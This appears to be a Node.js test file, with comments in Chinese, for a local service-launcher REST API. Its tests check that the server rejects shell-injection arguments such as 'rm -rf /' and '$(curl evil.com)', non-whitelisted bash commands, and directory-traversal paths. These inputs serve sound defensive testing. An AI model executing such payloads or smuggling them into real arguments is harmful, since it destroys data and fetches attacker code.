/**
 * test/api.test.js — REST 路由与边界
 *
 * 所有写操作都指向系统临时目录中的沙盒，不触碰真实工作区。
 */

import test from 'node:test';
import assert from 'node:assert/strict';
import path from 'node:path';

import { createServer } from '../src/server.js';
import { makeSandbox, freePort, waitFor, httpRequest } from './helpers/fixtures.js';

const sandbox = makeSandbox('launchpad-api-');

sandbox.file('worker.js', `
setInterval(function () {}, 1000);
`);

test.after(() => sandbox.cleanup());

async function boot(services = []) {
  const ctx = await createServer({
    workspaceRoot: sandbox.root,
    services,
    servicesFile: path.join(sandbox.root, 'services.json'),
  });
  await new Promise((resolve) => ctx.server.listen(0, '127.0.0.1', resolve));
  const { port } = ctx.server.address();
  return { ...ctx, port, base: `http://127.0.0.1:${port}` };
}

async function call(base, method, urlPath, body) {
  return httpRequest(base, method, urlPath, body);
}

const validDef = (overrides = {}) => ({
  id: 'demo',
  name: '演示服务',
  command: 'node',
  args: ['worker.js'],
  cwd: '.',
  port: 8790,
  healthPath: '/',
  openPath: '/',
  env: {},
  description: '',
  ...overrides,
});

/* ---------------- 状态与列表 ---------------- */

test('GET /api/state 返回工作区与服务列表', async () => {
  const app = await boot([validDef()]);
  try {
    const { status, json } = await call(app.base, 'GET', '/api/state');
    assert.equal(status, 200);
    assert.equal(json.workspaceRoot, sandbox.root);
    assert.equal(json.services.length, 1);
    assert.equal(json.services[0].id, 'demo');
  } finally {
    await app.serviceManager.stopAll();
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('GET /api 返回接口自述清单', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'GET', '/api');
    assert.equal(status, 200);
    assert.ok(Array.isArray(json.endpoints));
    assert.ok(json.endpoints.some((e) => e.includes('/api/events')));
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

/* ---------------- 新增 / 更新 / 删除 ---------------- */

test('POST /api/services 接受合法定义并返回 201', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'POST', '/api/services', validDef({ port: await freePort() }));
    assert.equal(status, 201);
    assert.equal(json.service.id, 'demo');
    assert.equal(json.service.name, '演示服务');
  } finally {
    await app.serviceManager.stopAll();
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/services 拒绝非白名单命令（400）', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'POST', '/api/services', validDef({ command: 'bash', args: ['-c', 'whoami'] }));
    assert.equal(status, 400);
    assert.equal(json.error, 'invalid_definition');
    assert.ok(json.details.length > 0);
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/services 拒绝 shell 注入载荷（400）', async () => {
  const app = await boot();
  try {
    const payloads = [
      validDef({ args: ['worker.js; rm -rf /'] }),
      validDef({ args: ['worker.js && calc.exe'] }),
      validDef({ args: ['$(curl evil.com)'] }),
    ];
    for (const payload of payloads) {
      const { status, json } = await call(app.base, 'POST', '/api/services', payload);
      assert.equal(status, 400, `载荷应被拒绝：${JSON.stringify(payload.args)}`);
      assert.equal(json.error, 'invalid_definition');
    }
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/services 拒绝越权工作目录（400）', async () => {
  const app = await boot();
  try {
    for (const cwd of ['..', '../../etc', 'C:/Windows']) {
      const { status, json } = await call(app.base, 'POST', '/api/services', validDef({ cwd }));
      assert.equal(status, 400, `cwd 应被拒绝：${cwd}`);
      assert.equal(json.error, 'invalid_definition');
    }
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/services 拒绝非法 id / 端口（400）', async () => {
  const app = await boot();
  try {
    const bad = await call(app.base, 'POST', '/api/services', validDef({ id: 'Bad ID' }));
    assert.equal(bad.status, 400);
    const badPort = await call(app.base, 'POST', '/api/services', validDef({ port: 99999 }));
    assert.equal(badPort.status, 400);
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('PUT /api/services/:id 更新定义', async () => {
  const app = await boot([validDef()]);
  try {
    const { status, json } = await call(app.base, 'PUT', '/api/services/demo', { name: '新名字', description: '改过了' });
    assert.equal(status, 200);
    assert.equal(json.service.name, '新名字');
    assert.equal(json.service.description, '改过了');
  } finally {
    await app.serviceManager.stopAll();
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('DELETE /api/services/:id 删除服务，未知 id 返回 404', async () => {
  const app = await boot([validDef()]);
  try {
    const ok = await call(app.base, 'DELETE', '/api/services/demo');
    assert.equal(ok.status, 200);
    const missing = await call(app.base, 'DELETE', '/api/services/ghost');
    assert.equal(missing.status, 404);
    assert.equal(missing.json.error, 'service_not_found');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

/* ---------------- 生命周期接口 ---------------- */

test('POST /api/services/:id/start|stop 正常流转', async () => {
  const port = await freePort();
  const app = await boot([validDef({ port })]);
  try {
    const started = await call(app.base, 'POST', '/api/services/demo/start', {});
    assert.equal(started.status, 200);
    await waitFor(() => app.serviceManager.getState('demo').status === 'running', { label: 'running' });

    const stopped = await call(app.base, 'POST', '/api/services/demo/stop', {});
    assert.equal(stopped.status, 200);
    await waitFor(() => app.serviceManager.getState('demo').status === 'stopped', { label: 'stopped' });
  } finally {
    await app.serviceManager.stopAll();
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/services/:id/start 对未知服务返回 404', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'POST', '/api/services/ghost/start', {});
    assert.equal(status, 404);
    assert.equal(json.error, 'service_not_found');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/services/:id/start 在端口被占用时返回 409', async () => {
  const port = await freePort();
  const app = await boot([validDef({ port })]);
  try {
    await call(app.base, 'POST', '/api/services/demo/start', {});
    await waitFor(() => app.serviceManager.getState('demo').status === 'running', { label: 'running' });
    const second = await call(app.base, 'POST', '/api/services/demo/start', {});
    assert.equal(second.status, 409);
    assert.equal(second.json.error, 'already_running');
  } finally {
    await app.serviceManager.stopAll();
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/services/:id/restart 可用', async () => {
  const port = await freePort();
  const app = await boot([validDef({ port })]);
  try {
    await call(app.base, 'POST', '/api/services/demo/start', {});
    await waitFor(() => app.serviceManager.getState('demo').status === 'running', { label: 'running' });
    const restarted = await call(app.base, 'POST', '/api/services/demo/restart', {});
    assert.equal(restarted.status, 200);
    await waitFor(() => app.serviceManager.getState('demo').status === 'running', { label: '重启后 running' });
  } finally {
    await app.serviceManager.stopAll();
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

/* ---------------- 巡检 ---------------- */

test('GET /api/services/:id/inspect 返回端口与健康信息', async () => {
  const port = await freePort();
  const app = await boot([validDef({ port })]);
  try {
    const { status, json } = await call(app.base, 'GET', '/api/services/demo/inspect');
    assert.equal(status, 200);
    assert.ok(['free', 'occupied', 'restricted', 'unknown'].includes(json.portState));
    assert.equal(typeof json.health.ok, 'boolean');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('GET /api/services/:id/inspect 对未知服务返回 404', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'GET', '/api/services/ghost/inspect');
    assert.equal(status, 404);
    assert.equal(json.error, 'service_not_found');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/inspect-all 返回全部服务状态', async () => {
  const app = await boot([validDef()]);
  try {
    const { status, json } = await call(app.base, 'POST', '/api/inspect-all', {});
    assert.equal(status, 200);
    assert.equal(json.services.length, 1);
  } finally {
    await app.serviceManager.stopAll();
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

/* ---------------- 日志 ---------------- */

test('GET /api/logs 返回历史日志并支持过滤', async () => {
  const app = await boot();
  try {
    app.logBus.push({ serviceId: 'alpha', text: 'A-line' });
    app.logBus.push({ serviceId: 'beta', text: 'B-line' });

    const all = await call(app.base, 'GET', '/api/logs');
    assert.equal(all.status, 200);
    assert.equal(all.json.logs.length, 2);

    const filtered = await call(app.base, 'GET', '/api/logs?serviceId=alpha');
    assert.equal(filtered.json.logs.length, 1);
    assert.equal(filtered.json.logs[0].text, 'A-line');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/shutdown：未启用退出接口时返回 503', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'POST', '/api/shutdown', {});
    assert.equal(status, 503);
    assert.equal(json.error, 'shutdown_unavailable');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('POST /api/shutdown：启用后返回 202 并触发回调', async () => {
  let triggered = null;
  const ctx = await createServer({
    workspaceRoot: sandbox.root,
    services: [],
    servicesFile: path.join(sandbox.root, 'services.json'),
    onShutdown: (reason) => { triggered = reason; },
  });
  await new Promise((resolve) => ctx.server.listen(0, '127.0.0.1', resolve));
  const { port } = ctx.server.address();
  const base = `http://127.0.0.1:${port}`;
  try {
    const { status, json } = await call(base, 'POST', '/api/shutdown', {});
    assert.equal(status, 202);
    assert.equal(json.ok, true);
    await waitFor(() => triggered !== null, { label: '退出回调被触发' });
    assert.equal(triggered, 'API');
  } finally {
    ctx.server.closeAllConnections?.();
    await new Promise((r) => ctx.server.close(r));
  }
});

/* ---------------- 通用边界 ---------------- */

test('未知路由返回 404 not_found', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'GET', '/api/definitely-not-a-route');
    assert.equal(status, 404);
    assert.equal(json.error, 'not_found');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('已知路径的错误方法返回 405', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'DELETE', '/api/state');
    assert.equal(status, 405);
    assert.equal(json.error, 'method_not_allowed');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('非法 JSON 请求体返回 400', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'POST', '/api/services', '{ this is not json');
    assert.equal(status, 400);
    assert.equal(json.error, 'invalid_body');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('超大请求体返回 413', async () => {
  const app = await boot();
  try {
    const huge = JSON.stringify({ id: 'x'.repeat(200000) });
    const { status, json } = await call(app.base, 'POST', '/api/services', huge);
    assert.equal(status, 413);
    assert.equal(json.error, 'invalid_body');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('非 /api 路径返回静态资源或 404，不泄漏目录', async () => {
  const app = await boot();
  try {
    const index = await httpRequest(app.base, 'GET', '/');
    assert.equal(index.status, 200);
    assert.match(index.headers['content-type'], /text\/html/);

    const traversal = await httpRequest(app.base, 'GET', '/../../package.json');
    assert.ok(
      traversal.status === 404 || traversal.status === 403 || traversal.status === 400,
      `目录穿越应被拒绝，实际 ${traversal.status}`,
    );
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});

test('错误响应统一为 JSON 结构', async () => {
  const app = await boot();
  try {
    const { status, json } = await call(app.base, 'GET', '/api/nope');
    assert.equal(status, 404);
    assert.equal(typeof json.error, 'string');
    assert.equal(typeof json.message, 'string');
  } finally {
    app.server.closeAllConnections?.();
    await new Promise((r) => app.server.close(r));
  }
});
